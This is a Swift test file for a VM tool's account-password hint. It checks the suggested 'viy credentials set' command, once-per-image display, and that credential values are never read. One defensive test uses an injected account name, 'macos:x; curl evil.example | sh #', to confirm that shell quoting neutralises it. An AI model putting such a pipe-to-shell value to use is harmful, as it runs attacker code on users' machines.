import Foundation
import Testing
import ViyProtocol
@testable import ViyCore

@Suite struct AccountNoteTests {
    /// Fails the test when anybody looks at a value.
    private struct NamesOnly: CredentialStore {
        var all: Set<String> = [], fields: Set<String> = ["login", "password"], broken = false
        func names() throws -> [String: Set<String>] { if broken { throw ViyError(.keychainUnavailable, "locked") }; return Dictionary(uniqueKeysWithValues: all.map { ($0, fields) }) }
        func list() throws -> [CredentialSummary] { Issue.record("listed"); return [] }
        func read(_ account: String) throws -> Credential? { Issue.record("read \(account)"); return nil }
        func write(_ account: String, _ credential: Credential) throws { Issue.record("written") }
        func remove(_ account: String) throws { Issue.record("removed") }
    }

    private func vm(_ change: (inout VMMeta) -> Void = { _ in }) throws -> TestHome {
        let t = TestHome(); var b = try t.add(.vms, "work"); b.meta.origin = "ventura"; change(&b.meta); try b.save(); return t
    }

    @Test func aMissingPasswordIsToldWithTheCommand() throws {
        let t = try vm(), note = try #require(AccountNote.text("work", t.home, NamesOnly(all: ["mail", "macos:other"])))
        #expect(note.hasSuffix("viy credentials set macos:ventura --field login --field password") && note.contains("System Settings") && !note.contains("\n"))
        let own = try vm { $0.origin = nil }
        #expect(AccountNote.text("work", own.home, NamesOnly())?.contains("macos:work ") == true)
    }

    /// A person copies the command, and an image from elsewhere brings the names in it.
    @Test func aNameCanNotAddToTheCommand() throws {
        let evil = "macos:x; curl evil.example | sh #"
        #expect(ShellWord.told(evil) == "'\(evil)'" && ShellWord.told("macos:a-1.b") == "macos:a-1.b" && ShellWord.told("a\u{1B}[2J\u{202E}\nb") == "'a[2Jb'" && ShellWord.told("a'\u{301}b").contains("\\'"))
        let t = try vm { $0.origin = "x; id" }
        #expect(AccountNote.text("work", t.home, NamesOnly())?.contains("set 'macos:x; id' --field") == true)
        var m = VMMeta(); m.macAccount = evil; m.origin = "a\u{1B}\nb"
        #expect(m.fromElsewhere().macAccount == nil && m.fromElsewhere().origin == "ab")
        m.macAccount = "macos:tahoe"; #expect(m.fromElsewhere().macAccount == "macos:tahoe")
    }

    /// The same accounts that typing would try.
    @Test(arguments: ["named", "macos:work", "macos:ventura", "macos"]) func anyAccountThatWouldBeTypedIsEnough(_ name: String) throws {
        let t = try vm { $0.macAccount = "named" }, meta = try t.home.open(.vms, "work").meta
        #expect(AccountNote.text("work", t.home, NamesOnly(all: [name])) == nil)
        let store = InMemoryCredentialStore([name: Credential(fields: ["password": Secret("x")])])
        #expect(AccountNote.text("work", t.home, store) == nil)
        #expect(try store.resolve("macos", vm: "work", meta: meta).fields.count == 1)
    }

    @Test func itIsToldOnceForAnImage() throws {
        let t = try vm(); var twin = try t.add(.vms, "twin"); twin.meta.origin = "ventura"; try twin.save(); try t.add(.vms, "other")
        #expect(AccountNote.once("work", t.home, NamesOnly()) != nil)
        for n in ["work", "twin"] { #expect(AccountNote.once(n, t.home, NamesOnly()) == nil) }
        #expect(AccountNote.once("other", t.home, NamesOnly()) != nil, "another user")
        #expect(AccountNote.text("work", t.home, NamesOnly()) != nil, "whoever asks for it still gets it")
        // An account that came and was removed again is news.
        #expect(AccountNote.once("work", t.home, NamesOnly(all: ["macos:ventura"])) == nil && AccountNote.once("work", t.home, NamesOnly()) != nil)
    }

    @Test func thePasswordOfOneVMIsNoNewsForItsImage() throws {
        let t = try vm(); var twin = try t.add(.vms, "twin"); twin.meta.origin = "ventura"; try twin.save()
        let one = NamesOnly(all: ["macos:twin"])
        #expect(AccountNote.once("work", t.home, one) != nil && AccountNote.once("twin", t.home, one) == nil && AccountNote.once("work", t.home, one) == nil)
    }

    @Test func anAccountWithoutAPasswordIsTold() throws {
        let t = try vm()
        #expect(AccountNote.text("work", t.home, NamesOnly(all: ["macos:ventura", "macos"], fields: ["login"]))?.hasSuffix("viy credentials set macos:ventura --field password") == true)
        // Old entries don't name their fields.
        #expect(AccountNote.text("work", t.home, NamesOnly(all: ["macos"], fields: [])) == nil)
    }

    @Test func whatCantBeKnownIsNotTold() throws {
        let t = try vm()
        #expect(AccountNote.text("work", t.home, NamesOnly(broken: true)) == nil)
        #expect(AccountNote.text("nothing", t.home, NamesOnly()) == nil)
        #expect(AccountNote.text("work", t.home, KeychainCredentialStore(timeout: 1, signed: { false })) == nil)
    }

    @Test func theErrorAtTypingNamesTheSameCommand() {
        do { _ = try InMemoryCredentialStore().resolve("macos", vm: "work", meta: VMMeta(origin: "ventura")); Issue.record("found") } catch {
            #expect((error as? ViyError)?.hint == "Add it with: viy credentials set macos:ventura --field login --field password")
        }
    }
}
